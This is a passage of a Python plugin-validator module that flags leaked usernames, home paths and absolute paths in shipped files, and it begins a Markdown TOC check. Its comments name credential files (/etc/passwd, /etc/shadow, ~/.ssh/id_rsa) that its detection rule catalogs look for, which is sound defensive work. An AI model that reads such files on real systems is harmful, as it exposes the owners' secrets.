            if not is_scannable_text_file(filepath):
                continue

            files_checked += 1

            issues = scan_file_for_private_info(filepath, report, rel_path, additional_usernames)
            total_issues += issues

    return files_checked, total_issues


def validate_no_private_info(
    root_path: Path,
    report: ValidationReport,
    additional_usernames: set[str] | None = None,
) -> None:
    """Validate that a directory contains no private information.

    This is the main entry point for private info scanning.
    Checks for:
    - Private usernames in paths (CRITICAL)
    - Generic home directory paths (MAJOR)
    - Hardcoded absolute paths (MAJOR)

    Args:
        root_path: Root directory to scan
        report: ValidationReport to add results to
        additional_usernames: Extra usernames to check beyond PRIVATE_USERNAMES
    """
    files_checked, issues_found = scan_directory_for_private_info(root_path, report, additional_usernames)

    if issues_found == 0:
        report.passed(f"No private info found ({files_checked} files checked)")
    else:
        report.info(f"Found {issues_found} private info issue(s) in {files_checked} files")


def _segment_is_system_path(segment: str) -> bool:
    """True if a single path segment is a non-rewritable FHS system location.

    A segment qualifies when it IS one of ``_SYSTEM_PATH_ROOTS`` exactly or is a
    child of one (``<root>/...``). A ``/Users/...``, ``/home/...`` or
    ``/root/...`` segment does NOT qualify (those roots are excluded), so a run
    containing one still fires.
    """
    return any(segment == root or segment.startswith(root + "/") for root in _SYSTEM_PATH_ROOTS)


def _is_system_path_run(matched_text: str) -> bool:
    """True if ``matched_text`` is a colon-joined ``PATH``-shaped run (issue #158).

    A run qualifies ONLY when it has ≥2 non-empty segments and EVERY segment is
    an FHS system directory (see ``_segment_is_system_path``). This clears the
    exact false positive #158 reported — an observed daemon ``PATH`` value like
    ``/usr/bin:/bin:/usr/sbin:/sbin`` quoted in a design doc, which the two
    existing ``/``-terminated prefix allowlists miss because a ``PATH`` element
    is followed by ``:`` not ``/``.

    FN-safe: a run that mixes in a ``/Users/…``, ``/home/…`` or ``/root/…``
    segment (a real dev/home-path leak) has a non-system segment → returns
    False → the finding still fires (and that segment ALSO fires the separate
    home-directory-path pattern). An empty segment (leading/trailing/double
    colon = an implicit ``.`` CWD element) also fails the check, so a suspicious
    empty ``PATH`` element is never cleared.
    """
    if ":" not in matched_text:
        return False
    segments = matched_text.split(":")
    if len(segments) < 2:
        return False
    return all(seg and _segment_is_system_path(seg) for seg in segments)


# Comment markers of the CONFIG formats that really have them (RC-6).
# Deliberately per-format — a marker is only honoured for a format that actually
# uses it, so `#` is never blanket-applied. JSON proper has NO comments and is
# therefore absent; `.json5` is the commented JSON dialect (`//` line comments).
# `--` (SQL/Lua) is not a comment marker in ANY of these formats, so it is absent
# too. `;` is a genuine full-line comment in INI/CFG (configparser honours both
# `#` and `;`).
_CONFIG_COMMENT_MARKERS: dict[str, tuple[str, ...]] = {
    ".yml": ("#",),
    ".yaml": ("#",),
    ".toml": ("#",),
    ".ini": ("#", ";"),
    ".cfg": ("#", ";"),
    ".json5": ("//",),
}


def _is_config_file_comment_line(filepath: Path, content: str, match_start: int) -> bool:
    """True if ``match_start`` lies on a full-line COMMENT of a config file (RC-6).

    A "comment line" is a line whose FIRST non-whitespace run is the comment
    marker of THAT file's format. This is what makes the trailing-comment trap
    safe: ``key: /opt/x   # note`` starts with ``key:``, so it is a VALUE line and
    is NOT cleared — only a line that is a comment in its entirety.

    Narrow by construction:

    * Only the formats in ``_CONFIG_COMMENT_MARKERS`` — a file type with no
      comment syntax (``.json``) can never satisfy this, and neither can source
      code (``.py`` / ``.sh``), where a path in a comment is still a leak risk
      (it can carry a real username).
    * The CALLER additionally restricts the clear to the ``system absolute path``
      pattern, so a ``/Users/<name>/…`` or ``C:\\Users\\<name>\\…`` home path in a
      config comment still fires, and the separate CRITICAL private-username scan
      never consults this helper at all.

    Known, accepted limitation: a line inside a multi-line string/block scalar
    (a TOML ``\"\"\"…\"\"\"`` body, a YAML ``|`` block) that itself begins with the
    marker is treated as a comment. Inside a YAML block scalar that is CORRECT
    (the block is usually a script, where ``#`` is a shell comment); inside a TOML
    multi-line string it would clear a system-path portability nit in string data.
    That residue is bounded to a non-leak, non-executable portability finding on a
    fixed OS path — the narrowest possible over-clear, and it cannot touch a home
    path or a security rule.
    """
    markers = _CONFIG_COMMENT_MARKERS.get(filepath.suffix.lower())
    if not markers:
        return False

    line_start = content.rfind("\n", 0, match_start) + 1
    line_end = content.find("\n", match_start)
    if line_end == -1:
        line_end = len(content)
    line = content[line_start:line_end]

    stripped = line.lstrip()
    if not any(stripped.startswith(marker) for marker in markers):
        return False

    # The match must lie in the comment BODY (at or after the marker). Belt-and-
    # braces: on a comment line every match already does, but this makes it
    # impossible for a future pattern that can match leading whitespace to be
    # cleared by a marker that starts after it.
    marker_offset = line_start + (len(line) - len(stripped))
    return match_start >= marker_offset


def build_home_anchored_username_patterns(usernames: set[str]) -> list[tuple[re.Pattern[str], str]]:
    """Patterns that match a private username ONLY where it names a home dir.

    Forms: `/Users/<u>`, `/home/<u>`, `<drive>:\\Users\\<u>` (single or
    JSON-doubled backslashes), `<drive>:/Users/<u>`, and `~<u>/`. The name must
    be followed by a non-name character (`/`, `\\`, quote, space, end) so
    `/Users/<u>ish` does not match. A bare `/<u>/` segment is deliberately NOT
    matched: for a common-word name it fires on `/dev/null`, `/opt/dev/x`.
    Case-insensitive, like the path conventions it models.
    """
    patterns: list[tuple[re.Pattern[str], str]] = []
    end = r"(?![\w.\-])"
    for username in usernames:
        u = re.escape(username)
        patterns.extend(
            [
                (re.compile(rf"/Users/{u}{end}", re.IGNORECASE), f"macOS private path with username '{username}'"),
                (re.compile(rf"/home/{u}{end}", re.IGNORECASE), f"Linux private path with username '{username}'"),
                (
                    re.compile(rf"\b[A-Za-z]:(?:\\{{1,2}}|/)Users(?:\\{{1,2}}|/){u}{end}", re.IGNORECASE),
                    f"Windows private path with username '{username}'",
                ),
                (re.compile(rf"(?<![\w~])~{u}/", re.IGNORECASE), f"home shorthand with username '{username}'"),
            ]
        )
    return patterns


def scan_file_for_private_usernames(
    filepath: Path,
    report: ValidationReport,
    rel_path: str,
) -> int:
    """Report every private username embedded in a path in `filepath` (CRITICAL).

    A private username is a LEAK in any file, so `validate_no_absolute_paths`
    runs this on EVERY shipped text file, BEFORE the portability-only skips
    (CPV rule catalogs under `rules/`, vendored / excluded subtrees) apply.
    Those skips exist because pattern strings and upstream import aliases read
    as "absolute paths"; none of that makes a real username in the same file
    harmless (R2, TRDD-GOXSY4RT). Split out of `scan_file_for_absolute_paths`
    so the two rules can have different file scopes.

    Matching uses `build_home_anchored_username_patterns`: the username only
    counts directly after a home root (`/Users/<u>`, `/home/<u>`,
    `C:\\Users\\<u>`, `~<u>/`) and must end at a non-name character — never as
    a substring of another word, and never as a bare segment elsewhere
    (`/dev/null` is not a leak for a user named `dev`). The wider-scope
    `build_private_path_patterns` (bare `/<u>/` segment) stays for the
    private-info scanner; it is too loose for a CRITICAL on every file.

    Known limit, by design: `PRIVATE_USERNAMES` is read at CALL time and holds
    only what this machine can tell us. On a CI runner the login, `$HOME` and
    `$USER` belong to the runner, not to the plugin author, so the list there
    contains only what `CLAUDE_PRIVATE_USERNAMES` provides. An author's
    unknown home path is caught on CI by the portability rule
    (`scan_file_for_absolute_paths`), not by this scan.

    Returns:
        Number of private-username findings.
    """
    try:
        # errors="replace": every undecodable byte becomes one U+FFFD, so the
        # text keeps its shape and reported line numbers match the file.
        content = filepath.read_text(errors="replace")
    except Exception:
        return 0

    issues_found = 0
    for pattern, desc in build_home_anchored_username_patterns(PRIVATE_USERNAMES):
        for match in pattern.finditer(content):
            line_num = content[: match.start()].count("\n") + 1
            issues_found += 1
            report.critical(
                f"Private path leaked: {desc} - '{match.group(0)}' (use relative path or ${{CLAUDE_PLUGIN_ROOT}})",
                rel_path,
                line_num,
            )
    return issues_found


_RELATIVE_WORD_BEFORE_RE: re.Pattern[str] = re.compile(r"(?<![^\s\"\x27`(\[<=])[\w@+-][\w.@+\-/]*\Z")


def names_a_path_in_the_tree(filepath: Path, rel_path: str, content: str, start: int, path_text: str) -> bool:
    """True when the ``/home/...`` or ``/Users/...`` text at ``start`` is the tail of a relative path that exists
    inside the scanned tree, such as ``src/home/components/a.ts`` (issue 376).

    The text before a match cannot tell a relative path from a real home (three attempts hid ``/mnt/c/Users/x``,
    ``/Volumes/Macintosh HD/Users/x`` and a join of two strings), so the proof is the file system: the whole path
    must exist below the scanned root or below the folder of the file, without ``..`` and without a link that
    leaves the root. A path of somebody's machine does not exist there.
    """
    before = _RELATIVE_WORD_BEFORE_RE.search(content[max(0, start - 200) : start])
    if before is None:
        return False
    relative = Path(before.group(0) + path_text.replace("\\", "/"))
    if relative.is_absolute() or ".." in relative.parts:
        return False
    try:
        root = filepath.resolve().parents[len(Path(rel_path).parts) - 1]
        if (root / rel_path).resolve() != filepath.resolve():
            return False
        return any(
            candidate.exists() and candidate.resolve().is_relative_to(root)
            for candidate in (root / relative, filepath.resolve().parent / relative)
        )
    except (OSError, ValueError, IndexError):
        return False


def scan_file_for_absolute_paths(
    filepath: Path,
    report: ValidationReport,
    rel_path: str,
) -> int:
    """Scan a file for ANY absolute paths (stricter plugin validation).

    In plugins, ALL paths should be relative to ${CLAUDE_PLUGIN_ROOT} or use
    environment variables like ${HOME}. Absolute paths break portability.

    This is the PORTABILITY rule only. The CRITICAL private-username scan
    lives in `scan_file_for_private_usernames`, which the caller runs on every
    shipped text file — including the files this rule's caller skips.

    Args:
        filepath: Absolute path to the file
        report: ValidationReport to add results to
        rel_path: Relative path for error messages

    Returns:
        Number of issues found
    """
    issues_found = 0

    try:
        content = filepath.read_text(errors="ignore")
    except Exception:
        return 0

    # Determine if this is a documentation file (more lenient) or code file (strict)
    doc_extensions = {".md", ".txt", ".html", ".rst", ".adoc"}
    is_doc_file = filepath.suffix.lower() in doc_extensions

    # Issue #57 Fix A — for .py files, parse once so the absolute-path loop can
    # suppress INERT data (a detector's pattern list, a test-input fixture
    # dict) while keeping any path that flows to a live fs/exec/network sink.
    # The data-vs-sink distinction is computed intrinsically from the AST,
    # never self-declared by the scanned plugin.
    py_tree = None
    is_py_test = False
    _inert_check = None
    if filepath.suffix.lower() == ".py":
        try:
            import ast as _ast

            from _skillaudit_python_context import (  # type: ignore[import-not-found]
                _is_python_test_file,
                abs_path_const_is_inert_py_data,
            )

            py_tree = _ast.parse(content)
            is_py_test = _is_python_test_file(str(filepath))
            _inert_check = abs_path_const_is_inert_py_data
        except Exception:
            py_tree = None
            _inert_check = None

    # Then check for ALL absolute paths (MAJOR)
    for pattern, desc in ABSOLUTE_PATH_PATTERNS:
        for match in pattern.finditer(content):
            matched_text = absolute_path_match_text(match, desc)

            # Skip if this looks like a regex pattern. Task G: a bare `.` is NOT
            # regex syntax, and only the username/first segment is inspected (4j).
            if _path_prefix_looks_like_regex(matched_text):
                continue

            # Issue #59 Section B — `@/…` is a TypeScript/JS import-path alias
            # (`@/` → project src root), not a filesystem absolute path. The
            # pattern captures the `/lib/…` tail after the `@`; skip when the
            # character immediately before the match is `@`.
            m_start = match.start(1) if match.lastindex else match.start(0)
            if m_start > 0 and content[m_start - 1] == "@":
                continue

            if desc == "home directory path" and names_a_path_in_the_tree(
                filepath, rel_path, content, m_start, matched_text
            ):
                continue

            # Skip allowed documentation paths — only in doc files, not in code/scripts
            if is_doc_file and (
                any(matched_text.startswith(prefix) for prefix in ALLOWED_DOC_PATH_PREFIXES)
                or _is_bare_system_dir(matched_text)
            ):
                continue

            # Skip if it's an environment variable reference
            if "${" in matched_text or matched_text.startswith("$"):
                continue

            # Extract username if it is a home path. Task G: `\` separators too,
            # because a Windows home path is no longer swallowed by the regex
            # skip (4j), so `C:\Users\…\` and `C:\Users\<name>\` must reach the
            # placeholder checks below like their `/Users/...` twins.
            username_match = re.search(_HOME_ROOT + r"([^\\/\s]+)(?:[\\/]|$)", matched_text)
            if username_match:
                extracted_username = username_match.group(1).lower()
                # Skip example usernames in documentation
                if extracted_username in EXAMPLE_USERNAMES:
                    continue
                # Issue #322 item 3: in Markdown (task cards, specs) a made-up account such as
                # `dev` or `u` names nobody; the CRITICAL private-username scan does not use this
                # set, so a real login is still found there.
                if extracted_username in _MARKDOWN_PLACEHOLDER_ACCOUNTS and str(rel_path).lower().endswith(
                    (".md", ".markdown")
                ):
                    continue
                # Issue #285 (owner decision 2026-11-28, TRDD-DH3PAC5I): an OS system
                # profile (Default, Public, All Users, Shared) is not a person, so no
                # private data. `all` is the first word of the whitespace-split
                # "All Users", so the text after the match is passed for that check.
                if is_system_profile_username(extracted_username, content[match.end() : match.end() + 16]):
                    continue
                # `/home/$USER/...`: an env-var username, not a literal one. The
                # bare `$` used to be swallowed by the metachar skip above; that
                # skip now fires only on a TRAILING `$` (task G item 3).
                if extracted_username.startswith("$"):
                    continue
                # `<name>` / `<user>`: a template placeholder. `<` cannot occur in
                # a real login name, so this hides no real home path.
                if extracted_username.startswith("<"):
                    continue

            line_num = content[: match.start()].count("\n") + 1

            # Issue #57 Fix A — suppress an INERT path literal in a .py file
            # (a detector's pattern list, a test-input fixture dict) that does
            # NOT feed a live fs/exec/network sink. Never suppresses a path
            # that reaches open() / subprocess / os.remove / requests, etc.
            if (
                _inert_check is not None
                and py_tree is not None
                and _inert_check(content, line_num, matched_text, is_py_test, tree=py_tree)
            ):
                continue

            # RC-6 — a system path inside a full-line COMMENT of a config file is
            # PROSE about a path, not a path the plugin uses: it is neither an
            # executable value nor a data field, so the rule's remediation
            # (`${CLAUDE_PLUGIN_ROOT}`) is inexpressible and the finding is never
            # actionable. Observed: `.mega-linter.yml` line 41 — a `#` comment
            # explaining that a workaround "would mean … hardcoding /usr/bin paths"
            # raised a MINOR, and a MINOR blocks `--strict` (exit 3), so a code
            # COMMENT blocked the plugin's publish.
            #
            # This is an FP fix, NOT a suppression, and is narrow on three axes:
            #   1. Only `system absolute path` (/usr, /opt, /etc, /var, …). A
            #      `/Users/<name>/…` or `C:\Users\<name>\…` home path in a config
            #      comment STILL fires — a comment can carry a real username, and
            #      that is the leak the rule exists to catch.
            #   2. Only a line whose first non-whitespace run IS the comment marker.
            #      A VALUE line with a trailing comment (`key: /opt/x  # note`) is
            #      not a comment line and still fires.
            #   3. Only config formats (.yml/.yaml/.toml/.ini/.cfg/.json5) — a path
            #      in a `.py`/`.sh` comment keeps firing (source-code prose is still
            #      a leak surface), and .json has no comments at all.
            # The CRITICAL private-username scan is a separate function
            # (`scan_file_for_private_usernames`) and is not reachable from here,
            # so it cannot be weakened by this clear.
            if desc == "system absolute path" and _is_config_file_comment_line(filepath, content, m_start):
                report.info(
                    f"System path in a config comment: '{matched_text[:60]}' - prose, not a path the plugin uses",
                    rel_path,
                    line_num,
                )
                continue

            # Issue #317 (Lane C review C1): NO severity downgrade for a bare temp root
            # (`/var/folders`, `/var/tmp`). A Batch 2 downgrade to INFO for "string array"
            # and "full-line comment" shapes was removed: those shapes are chosen by the
            # scanned plugin and include code that acts on the root (an argv array passed
            # to spawn/subprocess, `/**/ rmSync(...)`, a `*` continuation line). Pinned by
            # tests/test_issue_317_bare_temp_roots.py.
            issues_found += 1
            # System binary paths are expected for tool detection — downgrade to INFO.
            # Issue #158: ALSO downgrade a colon-joined `PATH`-shaped run of system
            # dirs (`/usr/bin:/bin:/usr/sbin:/sbin`) — an observed OS PATH value has
            # no plugin-relative form, so a portability finding on it is never
            # actionable. `_is_system_path_run` is FN-safe (a /Users, /home or /root
            # segment in the run keeps it firing).
            if desc == "system absolute path" and (
                any(matched_text.startswith(p) for p in _SYSTEM_BINARY_PREFIXES)
                or matched_text in _SYSTEM_BINARY_DIRS
                or _is_system_path_run(matched_text)
            ):
                report.info(f"System binary path: '{matched_text[:60]}' (OK for tool detection)", rel_path)
                issues_found -= 1  # Don't count this as an issue
                continue
            # Use MINOR for other system paths in scripts, MAJOR for home paths
            severity = "minor" if desc == "system absolute path" and not is_doc_file else "major"
            getattr(report, severity)(
                f"Absolute path found: '{matched_text[:60]}...' - use relative path, ${{CLAUDE_PLUGIN_ROOT}}, or ${{CLAUDE_PROJECT_DIR}}",
                rel_path,
                line_num,
            )

    return issues_found


def validate_no_absolute_paths(
    root_path: Path,
    report: ValidationReport,
    skip_dirs: set[str] | None = None,
    respect_gitignore: bool = True,
) -> None:
    """Validate that a plugin contains no absolute paths.

    This is a STRICT check for plugins. All paths should be:
    - Relative to plugin root (e.g., ./scripts/foo.py)
    - Using ${CLAUDE_PLUGIN_ROOT} for runtime resolution
    - Using ${HOME} or ~ for user home directory

    Args:
        root_path: Root directory to scan
        report: ValidationReport to add results to
        skip_dirs: Additional directories to skip
        respect_gitignore: If True, skip files/dirs listed in .gitignore
    """
    files_checked = 0
    total_issues = 0

    # Issue #237: a plugin-declared cpv.exclude_paths skips nothing. Its WARNING
    # is emitted once per run by warn_inert_cpv_keys (called from
    # validate_plugin.validate_manifest), not here, so it is not duplicated.

    # Use GitignoreFilter when respect_gitignore is True — it fully respects
    # .gitignore syntax (wildcards, negations, directory-only rules, etc.)
    from gitignore_filter import GitignoreFilter

    # Issue #71: an UNTRACKED build / dependency output dir (Rust target/, npm
    # node_modules/) holds build-machine paths, not the plugin's shipped surface,
    # so it is pruned (see the matching note in scan_directory_for_private_info).
    # Task G round 3 (h): a build/dependency dir name (PRIVATE_INFO_SKIP_DIRS,
    # SKIP_DIRS) is pruned only when git PROVES it holds no tracked content
    # (_keep_walk_dir). A tracked dist/ or build/ ships, so it is scanned, and a
    # non-git tree cannot prove anything, so nothing there is pruned by name.
    caller_skip = set(skip_dirs or ())
    if respect_gitignore:
        # TRDD-AQDK6633: .gitignore may hide a file only in a repository git proves; else nothing is ignored.
        gi = GitignoreFilter(root_path, tracked_safe=git_proves_tree(root_path) is None)
        walker = gi.walk(root_path, skip_dirs={".git"} | caller_skip)
    else:

        def _raw_walk():  # type: ignore[return]
            yield from os.walk(root_path)

        walker = _raw_walk()

    for dirpath, dirnames, filenames in walker:
        rel_dir = Path(dirpath).relative_to(root_path)
        # In-place prune: both walkers descend only into the names left here.
        dirnames[:] = [d for d in dirnames if _keep_walk_dir(root_path, rel_dir, d, caller_skip)]

        for filename in filenames:
            filepath = Path(dirpath) / filename
            rel_path = str(rel_dir / filename) if str(rel_dir) != "." else filename

            # Issue #85: a linked-worktree `.git` is a FILE (a `gitdir: …`
            # pointer), not a directory. The dir-skip in PRIVATE_INFO_SKIP_DIRS
            # only prunes a `.git` DIRECTORY during the walk; the pointer FILE
            # falls through and its absolute `gitdir:` path (which embeds the
            # validating machine's home + username) was flagged as a CRITICAL
            # private-path leak. `.git` — file OR dir — is pure git plumbing,
            # never plugin content. FN-safe: a leaked /Users/<user>/ path in any
            # TRACKED, shipped non-`.git` file is unaffected and still fires.
            if filename == ".git":
                continue

            # Point 1 (v2.114.0): scan EVERY text file, not just an extension
            # allowlist. A hardcoded absolute path can sit in any text file
            # (.info, .rst, LICENSE, a config) the plugin ships. Binary files
            # are skipped (text-regex on a binary is garbage).
            if not is_scannable_text_file(filepath):
                continue

            # R2 (TRDD-GOXSY4RT): the private-username scan runs HERE, before
            # every skip below. Those skips are PORTABILITY-rule scope (pattern
            # catalogs and vendored trees legitimately carry path-shaped
            # strings); a real private username in any of those files is still
            # a leak. Do not move this call below the skips.
            total_issues += scan_file_for_private_usernames(filepath, report, rel_path)

            # Skip CPV's own validation infrastructure — it contains path
            # patterns and allowlists as data constants, not hardcoded paths
            if filename == "cpv_validation_common.py":
                continue
            # Skip CPV's skillaudit pattern-classifier infrastructure. The
            # native scanner and the per-file-type context classifiers carry
            # host-sensitive-path DETECTION regexes (``/etc/passwd``,
            # ``/etc/shadow``, ``~/.ssh/id_rsa`` …) and reconnaissance-path
            # docstring examples — these are pattern SOURCES (what CPV looks
            # for in scanned plugins), not path references the validator
            # follows. Hash-anchored via the self-scan manifest, so a
            # malicious plugin can't spoof out by mimicking the filename.
            if filename == "cpv_skillaudit_native.py" or (
                filename.startswith("_skillaudit_") and filename.endswith("_context.py")
            ):
                continue
            # Skip CPV-internal rule catalogs under rules/ or scripts/rules/.
            # These JSON files contain regex pattern STRINGS that match
            # host-sensitive paths like /etc/passwd, /etc/shadow, /etc/cron —
            # they are pattern SOURCES (what we look for in scanned plugins),
            # not actual path references the validator follows. Hash-anchored
            # via the standard self-scan manifest, so a malicious plugin
            # can't spoof its way out by parking a file under rules/.
            # v2.99.3 (issue #32) — the canonical location is scripts/rules/
            # (inside the python package so it ships in the wheel); the bare
            # "rules/" form is kept for forward-compat with any external
            # plugin that mirrors CPV's pattern.
            rel_posix = rel_path.replace("\\", "/")
            if (rel_posix.startswith("rules/") or rel_posix.startswith("scripts/rules/")) and filename.endswith(
                ".json"
            ):
                continue

            # FP issue #127, narrowed by task G (#237 / #257): skip only UNTRACKED
            # content under a CPV-defined VENDORED_DIR_NAMES dir (an installed
            # node_modules/, a local build/). Every git-tracked file is scanned,
            # and a plugin-declared `cpv.exclude_paths` is ignored.
            if is_vendored_path(Path(rel_path), root_path):
                continue

            files_checked += 1

            issues = scan_file_for_absolute_paths(filepath, report, rel_path)
            total_issues += issues

    if total_issues == 0:
        report.passed(f"No absolute paths found ({files_checked} files checked)")
    else:
        report.info(f"Found {total_issues} absolute path(s) in {files_checked} files")


# =============================================================================
# TOC Embedding Validation — ensures .md files embed TOCs from referenced files
# =============================================================================

# Regex matching the heading LINE of a reference file's "## Table of Contents"
# section. The TOC block itself is collected by ``_scan_reference_toc_block``,
# a line scanner, never by a regex span: the old
# ``(.*?)(?=\n##\s|\Z)`` capture ended only at the next ``## `` heading, so a
# ``###`` heading, a blockquoted ``> ## ...`` heading, or a missing later H2
# let every body bullet of the document count as a TOC entry (issue #244).
_TOC_HEADING_RE = re.compile(r"(?im)^##\s*(?:table\s+of\s+contents|contents|toc|index)\s*$")

# Splits a markdown line into leading whitespace, blockquote markers, the
# whitespace after them, and the body. Used to measure a line's effective
# indentation inside or outside a blockquote.
_MD_LINE_SHAPE_RE = re.compile(r"^([ \t]*)((?:>[ \t]?)*)([ \t]*)(.*)$")
# A heading of ANY level, judged on the quote-stripped body (so ``> ## X``
# is a heading too).
_MD_HEADING_BODY_RE = re.compile(r"^#{1,6}(?:\s|$)")
# A list item (bullet or numbered), judged on the quote-stripped body.
_MD_LIST_BODY_RE = re.compile(r"^(?:[-*+]|\d+[.)])\s")


def _md_line_shape(line: str) -> tuple[int, str]:
    """Return (effective indentation, quote-stripped body) of a markdown line.

    The body is empty for a blank line and for a bare ``>`` line.
    """
    m = _MD_LINE_SHAPE_RE.match(line)
    if not m:  # pragma: no cover - the pattern matches every string
        return 0, line.strip()
    lead, _quote, inner, body = m.groups()
    return len(lead.expandtabs(4)) + len(inner.expandtabs(4)), body.rstrip()


def _scan_reference_toc_block(lines: list[str], start: int) -> list[str]:
    """Collect the list lines of a reference file's TOC, starting at ``start``.

    ``start`` is the index of the line right after the TOC heading. Rules:

    * Lines before the first list item (blank lines or an intro sentence) are
      skipped; a heading met before any list item means the TOC is empty.
    * From the first list item on, the block takes list items, indented
      continuation lines, and blank lines that sit BETWEEN items (a blank line
      is kept only when the next non-blank line is a list item or an indented
      continuation, so blank-line-separated groups of one TOC stay intact).
    * It stops at any heading of any level (including a blockquoted
      ``> ## ...``), at the first non-indented non-list line, or at EOF.

    This replaces the regex span that only ended at the next ``## `` heading
    and so swallowed every later body bullet (issue #244). Lines are returned
    quote-stripped and re-indented so ``_TOC_ENTRY_RE`` can match them.
    """
    n = len(lines)
    i = start
    while i < n:
        _ind, body = _md_line_shape(lines[i])
        if _MD_HEADING_BODY_RE.match(body):
            return []
        if _MD_LIST_BODY_RE.match(body):
            break
        i += 1
    block: list[str] = []
    while i < n:
        ind, body = _md_line_shape(lines[i])
        if not body:
            j = i + 1
            while j < n and not _md_line_shape(lines[j])[1]:
                j += 1
            if j >= n:
                break
            j_ind, j_body = _md_line_shape(lines[j])
            if _MD_HEADING_BODY_RE.match(j_body):
                break
            if not (_MD_LIST_BODY_RE.match(j_body) or j_ind > 0):
                break
            i = j
            continue
        if _MD_HEADING_BODY_RE.match(body):
            break
        if not (_MD_LIST_BODY_RE.match(body) or ind > 0):
            break
        block.append(" " * ind + body)
        i += 1
    return block


def _scan_embedded_toc_block(lines: list[str], anchor: int) -> str:
    """Return the text a link at line ``anchor`` may use as its embedded TOC.

    The block is the anchor line plus the contiguous list that belongs to it.
    It replaces the fixed 100-line window, which could never be satisfied by a
    TOC longer than ~100 entries and could also see unrelated later text
    (issue #245). Stop rules:

    * Link inside a list item at indentation ``i``: the block is that item's
      continuation, every following line indented deeper than ``i`` (nested
      items, an indented ``> A · B`` line). It stops at the first non-blank
      line indented ``<= i`` (a sibling item or a paragraph).
    * Link in a paragraph: blank lines right after the anchor are skipped, and
      the next line must be a list item, else the block is the anchor line
      only. With that first item's indentation ``b``, the block takes items at
      ``b`` and any line indented deeper than ``b``; it stops at a non-blank
      line that is neither (a paragraph, a less indented line).
    * Link in a paragraph whose NEXT line (no blank between) is a blockquote:
      the block is that contiguous run of quoted lines (CPV's one-line
      ``> A · B · C`` digest). It stops at a blank or bare ``>`` line, a
      non-quoted line, or a quoted heading.
    * In both list modes a blank line is kept only when the next non-blank line is
      indented deeper than the base (``i`` or ``b``): blank lines may separate
      nested parts of the SAME list, never a later separate list at the base
      level. Any heading of any level (including ``> #...``) and EOF stop the
      block. Indentation is measured after blockquote markers.
    """
    n = len(lines)
    if anchor >= n:
        return ""
    out = [lines[anchor]]
    a_ind, a_body = _md_line_shape(lines[anchor])
    i = anchor + 1
    in_item = bool(_MD_LIST_BODY_RE.match(a_body))
    if in_item:
        base = a_ind
    elif i < n and lines[i].lstrip().startswith(">"):
        # CPV's one-line digest shape: the TOC as a blockquote (``> A · B · C``)
        # on the line IMMEDIATELY after the link (no blank line between). The
        # block is that contiguous run of quoted, non-blank, non-heading lines.
        while i < n and lines[i].lstrip().startswith(">"):
            body = _md_line_shape(lines[i])[1]
            if not body or _MD_HEADING_BODY_RE.match(body):
                break
            out.append(lines[i])
            i += 1
        return "\n".join(out)
    else:
        while i < n and not _md_line_shape(lines[i])[1]:
            i += 1
        if i >= n:
            return "\n".join(out)
        first_ind, first_body = _md_line_shape(lines[i])
        if not _MD_LIST_BODY_RE.match(first_body):
            return "\n".join(out)
        base = first_ind
    while i < n:
        ind, body = _md_line_shape(lines[i])
        if not body:
            j = i + 1
            while j < n and not _md_line_shape(lines[j])[1]:
                j += 1
            if j >= n:
                break
            j_ind, j_body = _md_line_shape(lines[j])
            if _MD_HEADING_BODY_RE.match(j_body) or j_ind <= base:
                break
            i = j
            continue
        if _MD_HEADING_BODY_RE.match(body):
            break
        if in_item:
            belongs = ind > base
        else:
            belongs = ind > base or (ind == base and bool(_MD_LIST_BODY_RE.match(body)))
        if not belongs:
            break
        out.append(lines[i])
        i += 1
    return "\n".join(out)


# Regex to extract individual TOC heading titles from list items only.
# Must start with a list marker (-, *, +, or digit.) to avoid matching prose paragraphs.
_TOC_ENTRY_RE = re.compile(r"(?m)^[\s]*(?:[-*+]|\d+\.)\s+(?:\[([^\]]+)\]\([^)]*\)|(.+))")

# Regex to find markdown links pointing to .md files in references/
_MD_LINK_RE = re.compile(r"\[([^\]]+)\]\(((?:references/)?[^\s)]+\.md)\)")

# Regex to find backtick-enclosed references to .md files.
# Matches `references/foo.md` or `foo.md` (single backticks only).
# Lookbehind/lookahead prevent matching inside triple-backtick fences or
# double-backtick code spans. Group 2 captures the file path.
_BACKTICK_REF_RE = re.compile(r"(?<!`)`((?:[\w./-]+/)?[\w.-]+\.md)`(?!`)")


def extract_toc_headings(md_content: str) -> list[str]:
    """Extract TOC heading titles from a markdown file's Table of Contents section.

    Returns a list of heading title strings (stripped of numbering/links/bullets).
    Returns empty list if no TOC section is found.
    """
    m = _TOC_HEADING_RE.search(md_content)
    if not m:
        return []

    lines = md_content.split("\n")
    heading_line = md_content[: m.start()].count("\n")
    toc_block = "\n".join(_scan_reference_toc_block(lines, heading_line + 1))
    headings: list[str] = []

    for entry_match in _TOC_ENTRY_RE.finditer(toc_block):
        # Group 1 = link text [Title](#anchor), Group 2 = plain text
        title = (entry_match.group(1) or entry_match.group(2) or "").strip()
        if not title or title.startswith("---"):
            continue
        # Strip leading numbering like "1. " or "3a. "
        title_clean = re.sub(r"^\d+[a-z]?\.\s*", "", title).strip()
        if title_clean:
            headings.append(title_clean)

    return headings


# Files exempt from the TOC requirement — these file types serve
# structural roles and do not need a Table of Contents section.
_TOC_EXEMPT_NAMES = {
    "SKILL.md",
    "CLAUDE.md",
    # Vendor-doc reference files fetched verbatim from code.claude.com.
    # These are EMBEDDED canonical copies; we keep them byte-identical to
    # the upstream so future doc updates produce clean diffs. CPV's TOC
    # convention is not the upstream's — exempting these names lets us
    # embed the official docs without reformatting them.
    "plugins-reference.md",
    "skills-reference.md",
}
_TOC_EXEMPT_DIRS = {"agents", "commands", "rules"}

# Regex to detect list items (bulleted or numbered)
_LIST_ITEM_RE = re.compile(r"\s*(?:[-*+]|\d+\.)\s")


def _build_fenced_line_set(lines: list[str]) -> set[int]:
    """Return the set of 0-based line indices inside fenced code blocks.

    Tracks ``` and ~~~ fences (with optional language tag) using a toggle.
    Used to skip backtick references that appear in code examples.
    """
    inside: set[int] = set()
    in_code_block = False
    for idx, line in enumerate(lines):
        stripped = line.strip()
        if stripped.startswith("```") or stripped.startswith("~~~"):
            in_code_block = not in_code_block
            inside.add(idx)  # Fence line itself is "inside" too
            continue
        if in_code_block:
            inside.add(idx)
    return inside


def _is_toc_exempt(file_path: Path) -> bool:
    """Check if a file is exempt from the TOC requirement.

    Exempt: SKILL.md, CLAUDE.md, agent files under agents/,
    command files under commands/, rule files under rules/.
    The directory names are matched only INSIDE the enclosing plugin (the
    nearest ancestor holding `.claude-plugin/plugin.json`). A file outside any
    plugin (a standalone skill or agent tree) is matched on its OWN folder name
    only, never on folders further up.
